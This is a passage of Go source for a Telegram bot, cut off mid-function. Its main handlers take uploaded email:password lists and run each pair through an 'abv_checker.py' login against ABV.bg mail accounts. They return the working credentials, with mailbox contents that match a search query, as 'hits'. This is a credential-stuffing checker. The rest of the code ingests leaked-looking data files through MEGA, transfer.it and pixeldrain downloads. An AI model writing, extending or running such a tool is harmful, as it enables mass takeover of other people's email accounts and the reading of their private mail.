	fileMsgI, ok := abvReplyFiles.Load(chatID)
	if !ok {
		sendText(bot, chatID, "❌ No file found. Reply to a file with /abvbulk")
		return
	}
	fileMsg := fileMsgI.(*tgbotapi.Message)
	abvReplyFiles.Delete(chatID)
	
	doc := fileMsg.Document
	
	if query == "-" {
		query = ""
	}
	
	sendText(bot, chatID, fmt.Sprintf("📧 Starting ABV bulk check...\n📁 File: %s\n🔍 Query: %s", doc.FileName, query))
	
	// Download file
	fileConfig := tgbotapi.FileConfig{FileID: doc.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error: %v", err))
		return
	}
	
	fileURL := file.Link(botToken)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Download error: %v", err))
		return
	}
	defer resp.Body.Close()
	
	// Read credentials
	var creds [][]string
	scanner := bufio.NewScanner(resp.Body)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}
		parts := strings.SplitN(line, ":", 2)
		if len(parts) == 2 {
			creds = append(creds, []string{parts[0], parts[1]})
		}
	}
	
	if len(creds) == 0 {
		sendText(bot, chatID, "❌ No valid credentials found")
		return
	}
	
	// Run bulk check (same logic as handleABVBulkQuery)
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📧 *ABV Bulk Check*\n\n📊 Total: %d\n🔍 Query: %s\n\n⏳ Starting...", len(creds), query))
	initMsg.ParseMode = "Markdown"
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID
	
	var hits []string
	var fails []string
	var customs []string
	
	lastUpdate := time.Now()
	
	for i, cred := range creds {
		email := cred[0]
		password := cred[1]
		
		cmd := exec.Command("python3", "abv_checker.py", email, password, query)
		output, _ := cmd.CombinedOutput()
		
		var result map[string]interface{}
		if err := json.Unmarshal(output, &result); err != nil {
			fails = append(fails, fmt.Sprintf("%s:%s | Error: %v", email, password, err))
			continue
		}
		
		status, _ := result["status"].(string)
		
		switch status {
		case "SUCCESS":
			totalMails := "0"
			if tm, ok := result["total_mails"]; ok && tm != nil {
				totalMails = fmt.Sprintf("%v", tm)
			}
			messages := []string{}
			if msgs, ok := result["messages"].([]interface{}); ok {
				for _, m := range msgs {
					messages = append(messages, fmt.Sprintf("%v", m))
				}
			}
			hitLine := fmt.Sprintf("%s:%s | Mails: %s", email, password, totalMails)
			if len(messages) > 0 {
				hitLine += fmt.Sprintf(" | Found: %s", strings.Join(messages, ", "))
			}
			hits = append(hits, hitLine)
		case "CUSTOM":
			totalMails := "0"
			if tm, ok := result["total_mails"]; ok && tm != nil {
				totalMails = fmt.Sprintf("%v", tm)
			}
			customs = append(customs, fmt.Sprintf("%s:%s | Mails: %s | No match for query", email, password, totalMails))
		default:
			fails = append(fails, fmt.Sprintf("%s:%s", email, password))
		}
		
		if time.Since(lastUpdate) > 3*time.Second {
			pct := float64(i+1) / float64(len(creds)) * 100
			progressBar := makeProgressBar(pct)
			editMsgMarkdown(bot, chatID, msgID, fmt.Sprintf("📧 *ABV Bulk Check*\n\n%s %.1f%%\n\n✅ Hits: %d\n⚠️ Custom: %d\n❌ Fails: %d\n\n⏳ %d/%d",
				progressBar, pct, len(hits), len(customs), len(fails), i+1, len(creds)))
			lastUpdate = time.Now()
		}
	}
	
	timestamp := time.Now().Unix()
	
	if len(hits) > 0 {
		hitsFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_hits_%d.txt", timestamp))
		os.WriteFile(hitsFile, []byte(strings.Join(hits, "\n")), 0644)
		docOut := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(hitsFile))
		docOut.Caption = fmt.Sprintf("✅ *ABV Hits: %d*", len(hits))
		docOut.ParseMode = "Markdown"
		bot.Send(docOut)
		os.Remove(hitsFile)
	}
	
	if len(customs) > 0 {
		customFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_custom_%d.txt", timestamp))
		os.WriteFile(customFile, []byte(strings.Join(customs, "\n")), 0644)
		docOut := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(customFile))
		docOut.Caption = fmt.Sprintf("⚠️ *ABV Custom: %d*", len(customs))
		docOut.ParseMode = "Markdown"
		bot.Send(docOut)
		os.Remove(customFile)
	}
	
	if len(fails) > 0 {
		failsFile := filepath.Join(ResultsDir, fmt.Sprintf("abv_fails_%d.txt", timestamp))
		os.WriteFile(failsFile, []byte(strings.Join(fails, "\n")), 0644)
		docOut := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(failsFile))
		docOut.Caption = fmt.Sprintf("❌ *ABV Fails: %d*", len(fails))
		docOut.ParseMode = "Markdown"
		bot.Send(docOut)
		os.Remove(failsFile)
	}
	
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Send(deleteMsg)
	
	summary := fmt.Sprintf("✅ *ABV Bulk Complete!*\n\n📊 Total: %d\n✅ Hits: %d\n⚠️ Custom: %d\n❌ Fails: %d",
		len(creds), len(hits), len(customs), len(fails))
	sendMarkdown(bot, chatID, summary)
}

func handleABVCheck(bot *tgbotapi.BotAPI, chatID int64, input string, userID int64) {
	// Parse input: email:password:query
	parts := strings.SplitN(input, ":", 3)
	if len(parts) < 2 {
		sendText(bot, chatID, "❌ Invalid format. Use: email:password:search_query")
		return
	}

	email := parts[0]
	password := parts[1]
	query := ""
	if len(parts) == 3 {
		query = parts[2]
	}

	sendText(bot, chatID, fmt.Sprintf("📧 Checking ABV.bg account...\n👤 %s\n🔍 Query: %s", email, query))

	// Run Python script
	cmd := exec.Command("python3", "abv_checker.py", email, password, query)
	output, err := cmd.CombinedOutput()

	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error: %v\n%s", err, string(output)))
		return
	}

	// Parse JSON result
	var result map[string]interface{}
	if err := json.Unmarshal(output, &result); err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Parse error: %v\nRaw: %s", err, string(output)))
		return
	}

	status := result["status"].(string)

	switch status {
	case "FAILURE":
		msg := result["message"].(string)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *Login Failed*\n\n👤 %s\n💬 %s", email, msg))
	case "SUCCESS":
		totalMails := "N/A"
		if tm, ok := result["total_mails"]; ok && tm != nil {
			totalMails = fmt.Sprintf("%v", tm)
		}
		
		messages := []string{}
		if msgs, ok := result["messages"].([]interface{}); ok {
			for _, m := range msgs {
				messages = append(messages, fmt.Sprintf("%v", m))
			}
		}
		
		msgText := fmt.Sprintf("✅ *Login Success!*\n\n👤 %s\n📬 Total Mails: %s", email, totalMails)
		if len(messages) > 0 {
			msgText += fmt.Sprintf("\n\n📨 *Messages (%d):*", len(messages))
			for i, m := range messages {
				if i >= 10 {
					msgText += fmt.Sprintf("\n... and %d more", len(messages)-10)
					break
				}
				msgText += fmt.Sprintf("\n• %s", m)
			}
		}
		sendMarkdown(bot, chatID, msgText)
	case "CUSTOM":
		customStatus := ""
		if cs, ok := result["custom_status"]; ok {
			customStatus = fmt.Sprintf("%v", cs)
		}
		totalMails := "N/A"
		if tm, ok := result["total_mails"]; ok && tm != nil {
			totalMails = fmt.Sprintf("%v", tm)
		}
		sendMarkdown(bot, chatID, fmt.Sprintf("⚠️ *%s*\n\n👤 %s\n📬 Total Mails: %s\n🔍 No messages matching query", customStatus, email, totalMails))
	case "ERROR":
		msg := result["message"].(string)
		sendMarkdown(bot, chatID, fmt.Sprintf("❌ *Error*\n\n💬 %s", msg))
	default:
		sendText(bot, chatID, fmt.Sprintf("Unknown status: %s\n%s", status, string(output)))
	}
}

func cleanAllData(bot *tgbotapi.BotAPI, chatID int64) {
	sendText(bot, chatID, "🗑 Cleaning all data...")

	// Get sizes before deletion
	dataSize := int64(0)
	indexSize := int64(0)
	if info, err := os.Stat(DataFile); err == nil {
		dataSize = info.Size()
	}
	if info, err := os.Stat(IndexDB); err == nil {
		indexSize = info.Size()
	}

	// Remove data file
	os.Remove(DataFile)
	// Remove index
	os.Remove(IndexDB)
	// Remove stats
	os.Remove("stats.txt")
	// Clear results dir
	os.RemoveAll(ResultsDir)
	os.MkdirAll(ResultsDir, 0755)
	// Clear uploads dir
	os.RemoveAll(UploadsDir)
	os.MkdirAll(UploadsDir, 0755)

	// Reset upload stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles = 0
	uploadStats.TotalLines = 0
	uploadStats.TotalSize = 0
	uploadStats.LastUpload = time.Time{}
	uploadStats.mu.Unlock()
	
	// Clear uploaded files tracking
	clearUploadedFiles()
	saveUploadedFiles()

	freedSpace := dataSize + indexSize

	msg := fmt.Sprintf(`✅ *All data cleaned!*

🗑 *Removed:*
├ Data file: %s
├ Index: %s
└ Total freed: %s

ℹ️ Use /upload to add new data.`,
		formatBytes(dataSize),
		formatBytes(indexSize),
		formatBytes(freedSpace))

	sendMarkdown(bot, chatID, msg)
}

func handleCleanSingleFile(bot *tgbotapi.BotAPI, chatID int64, msgID int, fileID string) {
	// Find the file in our tracking
	files := getUploadedFiles()
	var targetFile *UploadedFile
	for _, f := range files {
		if f.ID == fileID {
			fCopy := f
			targetFile = &fCopy
			break
		}
	}
	
	if targetFile == nil {
		editText(bot, chatID, msgID, "❌ File not found in tracking")
		return
	}
	
	// Remove from tracking
	removeUploadedFile(fileID)
	
	// Update stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles--
	uploadStats.TotalLines -= targetFile.Lines
	uploadStats.TotalSize -= targetFile.Size
	if uploadStats.TotalFiles < 0 {
		uploadStats.TotalFiles = 0
	}
	if uploadStats.TotalLines < 0 {
		uploadStats.TotalLines = 0
	}
	if uploadStats.TotalSize < 0 {
		uploadStats.TotalSize = 0
	}
	uploadStats.mu.Unlock()
	
	saveUploadStats()
	
	platformEmoji := getPlatformEmoji(targetFile.Platform)
	resultMsg := fmt.Sprintf(`✅ *File removed from tracking!*

%s *%s*
📦 Size: %s
📄 Lines: %d
🌐 Platform: %s

⚠️ Note: Data still in main file. Use "🗑 Delete ALL" to fully clean.`,
		platformEmoji, targetFile.Filename, formatBytes(targetFile.Size), targetFile.Lines, targetFile.Platform)
	
	editMsgMarkdown(bot, chatID, msgID, resultMsg)
}

// ============ MEGA FUNCTIONS ============

func handleMegaLogin(bot *tgbotapi.BotAPI, chatID int64, text string, userID int64) {
	parts := strings.SplitN(text, " ", 3)
	if len(parts) < 3 {
		sendText(bot, chatID, "❌ Usage: /megalogin <email> <password>")
		return
	}

	email := parts[1]
	password := parts[2]

	msgObj := tgbotapi.NewMessage(chatID, "🔄 Logging into MEGA...")
	sentMsg, _ := bot.Send(msgObj)

	// Create config file for megatools
	configPath := fmt.Sprintf("/tmp/megarc_%d", userID)
	configContent := fmt.Sprintf("[Login]\nUsername = %s\nPassword = %s\n", email, password)
	err := os.WriteFile(configPath, []byte(configContent), 0600)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, "❌ Error creating config")
		return
	}

	// Test login with megals
	cmd := exec.Command("megals", "--config", configPath, "/Root")
	output, err := cmd.CombinedOutput()

	if err != nil {
		os.Remove(configPath)
		errorMsg := strings.TrimSpace(string(output))
		if errorMsg == "" {
			errorMsg = err.Error()
		}
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("❌ Login failed: %s", errorMsg))
		return
	}

	// Save session
	megaSessions.Store(userID, MegaSession{
		ConfigPath: configPath,
		Email:      email,
		LoggedIn:   true,
	})

	editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("✅ Logged in as %s\n\nUse /megafiles to browse your files.", email))
}

func handleMegaLogout(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	if session, ok := megaSessions.Load(userID); ok {
		s := session.(MegaSession)
		os.Remove(s.ConfigPath)
		megaSessions.Delete(userID)
	}
	megaFilesCache.Delete(userID)
	sendText(bot, chatID, "✅ Logged out from MEGA")
}

func handleMegaFiles(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	sessionVal, ok := megaSessions.Load(userID)
	if !ok {
		sendText(bot, chatID, "❌ Not logged in! Use /megalogin email password")
		return
	}
	session := sessionVal.(MegaSession)

	msgObj := tgbotapi.NewMessage(chatID, "🔄 Fetching files from MEGA...")
	sentMsg, _ := bot.Send(msgObj)

	// Get files using megals
	cmd := exec.Command("megals", "--config", session.ConfigPath, "-l", "-R", "/Root")
	output, err := cmd.CombinedOutput()
	outputStr := string(output)
	
	if err != nil || strings.Contains(outputStr, "ERROR") {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("❌ Error: %s", outputStr))
		return
	}

	var files []MegaFile
	lines := strings.Split(outputStr, "\n")
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		parts := strings.Fields(line)
		if len(parts) >= 5 {
			handle := parts[0]
			ftype := parts[1]
			sizeStr := parts[2]
			// Reconstruct path (may have spaces)
			path := strings.Join(parts[4:], " ")
			name := filepath.Base(path)

			var size int64
			fmt.Sscanf(sizeStr, "%d", &size)

			if ftype == "0" { // File (not folder)
				files = append(files, MegaFile{
					Handle:   handle,
					Name:     name,
					Path:     path,
					Size:     size,
					IsFolder: false,
				})
			}
		}
	}

	if len(files) == 0 {
		editText(bot, chatID, sentMsg.MessageID, "❌ No files found in your MEGA account")
		return
	}

	// Cache ALL files
	megaFilesCache.Store(userID, files)

	// Create inline keyboard - show all files (max 20)
	var rows [][]tgbotapi.InlineKeyboardButton
	maxFiles := 20
	if len(files) < maxFiles {
		maxFiles = len(files)
	}

	for i := 0; i < maxFiles; i++ {
		f := files[i]
		// Use different icons for different file types
		icon := "📄"
		ext := strings.ToLower(filepath.Ext(f.Name))
		switch ext {
		case ".txt":
			icon = "📄"
		case ".zip", ".rar", ".7z":
			icon = "📦"
		case ".csv":
			icon = "📊"
		default:
			icon = "📁"
		}
		btnText := fmt.Sprintf("%s %s (%s)", icon, truncateString(f.Name, 25), formatBytes(f.Size))
		rows = append(rows, tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData(btnText, fmt.Sprintf("mega_dl_%d", i)),
		))
	}
	rows = append(rows, tgbotapi.NewInlineKeyboardRow(
		tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "mega_cancel"),
	))

	keyboard := tgbotapi.NewInlineKeyboardMarkup(rows...)

	moreText := ""
	if len(files) > 20 {
		moreText = fmt.Sprintf("\n\n_Showing first 20 of %d files_", len(files))
	}

	editMsg := tgbotapi.NewEditMessageText(chatID, sentMsg.MessageID,
		fmt.Sprintf("📁 *Your MEGA Files* (%d files)\n\nSelect a file to download and upload:%s", len(files), moreText))
	editMsg.ParseMode = "Markdown"
	editMsg.ReplyMarkup = &keyboard
	bot.Send(editMsg)
}

func handleMegaFileDownload(bot *tgbotapi.BotAPI, chatID int64, messageID int, callbackData string, userID int64) {
	// Parse file index
	var fileIdx int
	fmt.Sscanf(callbackData, "mega_dl_%d", &fileIdx)

	// Get cached files
	filesVal, ok := megaFilesCache.Load(userID)
	if !ok {
		editText(bot, chatID, messageID, "❌ Session expired. Use /megafiles again.")
		return
	}
	files := filesVal.([]MegaFile)

	if fileIdx >= len(files) {
		editText(bot, chatID, messageID, "❌ File not found")
		return
	}

	file := files[fileIdx]

	// Get session
	sessionVal, ok := megaSessions.Load(userID)
	if !ok {
		editText(bot, chatID, messageID, "❌ Not logged in. Use /megalogin")
		return
	}
	session := sessionVal.(MegaSession)

	editText(bot, chatID, messageID, fmt.Sprintf("⬇️ Downloading %s...", file.Name))

	// Download file
	cmd := exec.Command("megaget", "--config", session.ConfigPath, "--path", UploadsDir, file.Path)
	output, err := cmd.CombinedOutput()
	if err != nil {
		editText(bot, chatID, messageID, fmt.Sprintf("❌ Download failed: %s", string(output)))
		return
	}

	localPath := filepath.Join(UploadsDir, file.Name)

	// Check if file exists
	if _, err := os.Stat(localPath); os.IsNotExist(err) {
		editText(bot, chatID, messageID, "❌ Download failed: file not found")
		return
	}

	editText(bot, chatID, messageID, fmt.Sprintf("📤 Processing %s...", file.Name))

	// Process the file (append to data.txt)
	go processUploadedFile(bot, chatID, localPath, file.Name)
}

func handleMegaLink(bot *tgbotapi.BotAPI, chatID int64, text string, userID int64) {
	// Extract MEGA link using regex - support multiple formats
	megaPatterns := []string{
		`https?://mega\.nz/(?:file|folder)/[\w#!-]+`,
		`https?://mega\.co\.nz/#[!F][\w!-]+`,
		`https?://[\w]+\.userstorage\.mega\.co\.nz/dl/[^\s]+`,
	}
	
	var megaURL string
	for _, pattern := range megaPatterns {
		re := regexp.MustCompile(pattern)
		if match := re.FindString(text); match != "" {
			megaURL = match
			break
		}
	}

	if megaURL == "" {
		return
	}
	
	// Truncate URL for display
	displayURL := megaURL
	if len(displayURL) > 80 {
		displayURL = displayURL[:80] + "..."
	}
	msgObj := tgbotapi.NewMessage(chatID, fmt.Sprintf("⬇️ Downloading from MEGA...\n%s", displayURL))
	sentMsg, _ := bot.Send(msgObj)

	// Record start time to find new files
	startTime := time.Now()
	
	var downloadErr error
	
	// Check if it's a direct download URL (userstorage.mega.co.nz)
	if strings.Contains(megaURL, "userstorage.mega.co.nz") {
		// Use wget for direct download URLs
		cmd := exec.Command("wget", "-P", UploadsDir, "--content-disposition", "-q", megaURL)
		cmd.Dir = UploadsDir
		downloadErr = cmd.Run()
	} else {
		// Use megadl for standard MEGA links
		cmd := exec.Command("megadl", "--path", UploadsDir, megaURL)
		cmd.Dir = UploadsDir
		output, err := cmd.CombinedOutput()
		outputStr := strings.TrimSpace(string(output))
		
		if err != nil || strings.Contains(outputStr, "ERROR") || strings.Contains(outputStr, "failed") {
			errorMsg := outputStr
			if errorMsg == "" && err != nil {
				errorMsg = err.Error()
			}
			editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("❌ Download failed: %s", errorMsg))
			return
		}
	}
	
	if downloadErr != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("❌ Download failed: %v", downloadErr))
		return
	}

	// Find files created after start time
	var newestFile string
	var newestTime time.Time
	var newestSize int64
	filepath.Walk(UploadsDir, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return nil
		}
		// Only consider files created after we started download
		if info.ModTime().After(startTime) && info.ModTime().After(newestTime) {
			newestTime = info.ModTime()
			newestFile = path
			newestSize = info.Size()
		}
		return nil
	})

	if newestFile == "" {
		editText(bot, chatID, sentMsg.MessageID, "❌ Download failed: no file created")
		return
	}

	filename := filepath.Base(newestFile)
	editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("✅ Downloaded: %s (%s)\n📤 Processing...", filename, formatBytes(newestSize)))

	// Process the file
	processUploadedFile(bot, chatID, newestFile, filename)
}

func editText(bot *tgbotapi.BotAPI, chatID int64, messageID int, text string) {
	editMsg := tgbotapi.NewEditMessageText(chatID, messageID, text)
	bot.Send(editMsg)
}

func processUploadedFile(bot *tgbotapi.BotAPI, chatID int64, filePath string, filename string) {
	start := time.Now()

	// Get file info
	fileInfo, err := os.Stat(filePath)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error: %v", err))
		return
	}
	fileSize := fileInfo.Size()

	// Count lines
	newLines := int64(countLines(filePath))

	// Append to data file
	err = appendToDataFile(filePath)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Merge error: %v", err))
		os.Remove(filePath)
		return
	}

	// Update stats
	uploadStats.mu.Lock()
	uploadStats.TotalFiles++
	uploadStats.TotalLines += newLines
	uploadStats.TotalSize += fileSize
	uploadStats.LastUpload = time.Now()
	uploadStats.mu.Unlock()
	
	// Track uploaded file (MEGA)
	addUploadedFile(filename, "mega", fileSize, newLines)
	saveUploadStats()

	// Clean up
	os.Remove(filePath)

	// Get current data file size
	dataInfo, _ := os.Stat(DataFile)
	dataSize := int64(0)
	if dataInfo != nil {
		dataSize = dataInfo.Size()
	}

	processTime := time.Since(start)

	msg := fmt.Sprintf(`✅ *MEGA Upload Complete!*

📁 File: %s
📦 Size: %s
📝 Lines: %d
⏱ Time: %v

📊 *Database:*
└ Total size: %s

ℹ️ Use /upload to add new data.`,
		filename,
		formatBytes(fileSize),
		newLines,
		processTime.Round(time.Millisecond),
		formatBytes(dataSize))

	sendMarkdown(bot, chatID, msg)
}

// ============ TRANSFER.IT SUPPORT ============

type TransferItLink struct {
	URL      string
	Password string
}

func parseTransferItLinks(text string) []TransferItLink {
	// Pattern: https://transfer.it/t/CODE|password; or https://transfer.it/t/CODE;
	pattern := regexp.MustCompile(`(https?://transfer\.it/t/[a-zA-Z0-9]+)(?:\|([^;\s]+))?;`)
	matches := pattern.FindAllStringSubmatch(text, -1)
	
	var links []TransferItLink
	for _, match := range matches {
		link := TransferItLink{
			URL: match[1],
		}
		if len(match) > 2 && match[2] != "" {
			link.Password = match[2]
		}
		links = append(links, link)
	}
	return links
}

func handleTransferItLinks(bot *tgbotapi.BotAPI, chatID int64, text string, userID int64) {
	links := parseTransferItLinks(text)
	
	if len(links) == 0 {
		// Check if there's a transfer.it URL without proper format
		if strings.Contains(text, "transfer.it") {
			sendMarkdown(bot, chatID, `⚠️ *Invalid format!*

Please use the correct format:
• ` + "`https://transfer.it/t/CODE;`" + `
• ` + "`https://transfer.it/t/CODE|password;`" + `

Don't forget the semicolon at the end!

*Example:*
` + "`https://transfer.it/t/abc123;`" + `
` + "`https://transfer.it/t/xyz789|mypassword;`")
		}
		return
	}
	
	sendText(bot, chatID, fmt.Sprintf("📥 Processing %d transfer.it link(s)...", len(links)))
	
	for i, link := range links {
		processTransferItLink(bot, chatID, link, i+1, len(links), userID)
	}
	
	sendText(bot, chatID, fmt.Sprintf("✅ Finished processing %d link(s)!", len(links)))
}

func processTransferItLink(bot *tgbotapi.BotAPI, chatID int64, link TransferItLink, index int, total int, userID int64) {
	prefix := ""
	if total > 1 {
		prefix = fmt.Sprintf("[%d/%d] ", index, total)
	}
	
	passwordInfo := ""
	if link.Password != "" {
		passwordInfo = " (with password)"
	}
	
	msgObj := tgbotapi.NewMessage(chatID, fmt.Sprintf("%s⬇️ Downloading from transfer.it...%s\n%s", prefix, passwordInfo, link.URL))
	sentMsg, _ := bot.Send(msgObj)
	
	// Create temp directory for this download
	tempDir, err := os.MkdirTemp(UploadsDir, "transfer_")
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Error creating temp dir: %v", prefix, err))
		return
	}
	defer os.RemoveAll(tempDir)
	
	// Download using megatools or curl
	// transfer.it is powered by MEGA, so we try to extract the MEGA link
	filePath, filename, err := downloadTransferItFile(link.URL, link.Password, tempDir)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Download failed: %v", prefix, err))
		return
	}
	
	fileInfo, err := os.Stat(filePath)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ File error: %v", prefix, err))
		return
	}
	
	fileSize := fileInfo.Size()
	editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s✅ Downloaded: %s (%s)\n📤 Uploading to Telegram...", prefix, filename, formatBytes(fileSize)))
	
	// Check file size limit (50MB for bots)
	if fileSize > 50*1024*1024 {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ File too large for Telegram (max 50MB)\nSize: %s", prefix, formatBytes(fileSize)))
		return
	}
	
	// Upload to Telegram
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(filePath))
	doc.Caption = fmt.Sprintf("✅ %s\nSize: %s", filename, formatBytes(fileSize))
	_, err = bot.Send(doc)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Upload failed: %v", prefix, err))
		return
	}
	
	// Delete the status message on success
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, sentMsg.MessageID)
	bot.Request(deleteMsg)
}

func downloadTransferItFile(url string, password string, destDir string) (string, string, error) {
	// Extract transfer code from URL
	parts := strings.Split(url, "/t/")
	if len(parts) < 2 {
		return "", "", fmt.Errorf("invalid transfer.it URL")
	}
	code := strings.TrimSuffix(parts[1], "/")
	
	// Try to get the file using the transfer.it API or direct download
	// First, let's try a direct download approach
	
	// Method 1: Try direct download endpoints
	endpoints := []string{
		fmt.Sprintf("https://transfer.it/t/%s/download", code),
		fmt.Sprintf("https://transfer.it/api/v1/transfers/%s/download", code),
		fmt.Sprintf("https://transfer.it/download/%s", code),
	}
	
	for _, endpoint := range endpoints {
		downloadURL := endpoint
		if password != "" {
			if strings.Contains(downloadURL, "?") {
				downloadURL += "&password=" + password
			} else {
				downloadURL += "?password=" + password
			}
		}
		
		filePath, filename, err := tryDownload(downloadURL, destDir)
		if err == nil && filePath != "" {
			return filePath, filename, nil
		}
	}
	
	// Method 2: Use wget with cookies (handles JavaScript redirects)
	filePath, filename, err := downloadWithWget(url, password, destDir)
	if err == nil && filePath != "" {
		return filePath, filename, nil
	}
	
	// Method 3: Use megatools if available (since transfer.it uses MEGA backend)
	filePath, filename, err = downloadWithMegatools(url, destDir)
	if err == nil && filePath != "" {
		return filePath, filename, nil
	}
	
	return "", "", fmt.Errorf("all download methods failed")
}

func tryDownload(url string, destDir string) (string, string, error) {
	client := &http.Client{
		Timeout: 5 * time.Minute,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 10 {
				return fmt.Errorf("too many redirects")
			}
			return nil
		},
	}
	
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return "", "", err
	}
	
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "", "", err
	}
	defer resp.Body.Close()
	
	if resp.StatusCode != 200 {
		return "", "", fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	
	// Check if it's a file download (not HTML)
	contentType := resp.Header.Get("Content-Type")
	if strings.Contains(contentType, "text/html") {
		return "", "", fmt.Errorf("got HTML instead of file")
	}
	
	// Extract filename from Content-Disposition or URL
	filename := extractFilename(resp.Header.Get("Content-Disposition"), url)
	filePath := filepath.Join(destDir, filename)
	
	// Create file
	file, err := os.Create(filePath)
	if err != nil {
		return "", "", err
	}
	defer file.Close()
	
	_, err = io.Copy(file, resp.Body)
	if err != nil {
		os.Remove(filePath)
		return "", "", err
	}
	
	return filePath, filename, nil
}

func extractFilename(contentDisposition string, url string) string {
	if contentDisposition != "" {
		// Try to extract filename from Content-Disposition
		if strings.Contains(contentDisposition, "filename=") {
			re := regexp.MustCompile(`filename\*?=["']?(?:UTF-8'')?([^"';\n]+)["']?`)
			if match := re.FindStringSubmatch(contentDisposition); len(match) > 1 {
				return strings.TrimSpace(match[1])
			}
		}
	}
	
	// Extract from URL
	parts := strings.Split(url, "/")
	if len(parts) > 0 {
		lastPart := parts[len(parts)-1]
		if strings.Contains(lastPart, "?") {
			lastPart = strings.Split(lastPart, "?")[0]
		}
		if lastPart != "" && lastPart != "download" {
			return lastPart
		}
	}
	
	return "download_" + fmt.Sprintf("%d", time.Now().Unix())
}

func downloadWithWget(url string, password string, destDir string) (string, string, error) {
	// Record start time to find new files
	startTime := time.Now()
	
	args := []string{
		"-P", destDir,
		"--content-disposition",
		"--no-check-certificate",
		"--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
		"-q",
	}
	
	if password != "" {
		// Add password as query param or header depending on how transfer.it handles it
		if strings.Contains(url, "?") {
			url += "&password=" + password
		} else {
			url += "?password=" + password
		}
	}
	
	args = append(args, url)
	
	cmd := exec.Command("wget", args...)
	cmd.Run()
	
	// Find the downloaded file
	var newestFile string
	var newestTime time.Time
	filepath.Walk(destDir, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return nil
		}
		if info.ModTime().After(startTime) && info.ModTime().After(newestTime) {
			newestTime = info.ModTime()
			newestFile = path
		}
		return nil
	})
	
	if newestFile == "" {
		return "", "", fmt.Errorf("no file downloaded")
	}
	
	return newestFile, filepath.Base(newestFile), nil
}

func downloadWithMegatools(url string, destDir string) (string, string, error) {
	// Record start time to find new files
	startTime := time.Now()
	
	// Try megadl command
	cmd := exec.Command("megadl", "--path", destDir, url)
	cmd.Run()
	
	// Find the downloaded file
	var newestFile string
	var newestTime time.Time
	filepath.Walk(destDir, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() {
			return nil
		}
		if info.ModTime().After(startTime) && info.ModTime().After(newestTime) {
			newestTime = info.ModTime()
			newestFile = path
		}
		return nil
	})
	
	if newestFile == "" {
		return "", "", fmt.Errorf("no file downloaded")
	}
	
	return newestFile, filepath.Base(newestFile), nil
}

// ============ PIXELDRAIN SUPPORT ============

type PixeldrainLink struct {
	FileID string
	URL    string
}

func parsePixeldrainLinks(text string) []PixeldrainLink {
	var links []PixeldrainLink
	
	// Pattern 1: https://pixeldrain.com/u/FILEID
	pattern1 := regexp.MustCompile(`https?://pixeldrain\.com/u/([a-zA-Z0-9]+)`)
	// Pattern 2: https://pixeldrain.com/api/file/FILEID?download
	pattern2 := regexp.MustCompile(`https?://pixeldrain\.com/api/file/([a-zA-Z0-9]+)`)
	
	matches1 := pattern1.FindAllStringSubmatch(text, -1)
	for _, match := range matches1 {
		links = append(links, PixeldrainLink{
			FileID: match[1],
			URL:    match[0],
		})
	}
	
	matches2 := pattern2.FindAllStringSubmatch(text, -1)
	for _, match := range matches2 {
		// Avoid duplicates
		found := false
		for _, l := range links {
			if l.FileID == match[1] {
				found = true
				break
			}
		}
		if !found {
			links = append(links, PixeldrainLink{
				FileID: match[1],
				URL:    match[0],
			})
		}
	}
	
	return links
}

func handlePixeldrainLinks(bot *tgbotapi.BotAPI, chatID int64, text string, userID int64) {
	links := parsePixeldrainLinks(text)
	
